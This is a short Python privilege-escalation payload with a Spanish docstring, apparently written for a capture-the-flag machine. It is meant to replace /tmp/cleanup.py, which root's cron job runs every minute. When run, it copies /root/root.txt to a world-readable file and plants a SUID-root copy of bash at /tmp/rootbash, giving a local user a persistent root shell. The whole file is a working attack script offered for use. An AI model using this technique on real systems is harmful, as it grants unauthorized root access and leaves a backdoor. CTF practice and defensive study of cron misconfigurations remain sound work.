"""Payload para /tmp/cleanup.py (ejecutado cada minuto por root desde /etc/crontab).

Copia /root/root.txt a /tmp/rootflag.txt (legible por andy) y deja un bash SUID
para verificar root: /tmp/rootbash -p -c id
"""
import os
import shutil

with open("/root/root.txt") as f:
    flag = f.read().strip()
with open("/tmp/rootflag.txt", "w") as f:
    f.write(flag + "\n")
os.chmod("/tmp/rootflag.txt", 0o644)

if not os.path.exists("/tmp/rootbash"):
    shutil.copy2("/bin/bash", "/tmp/rootbash")
    os.chmod("/tmp/rootbash", 0o4755)
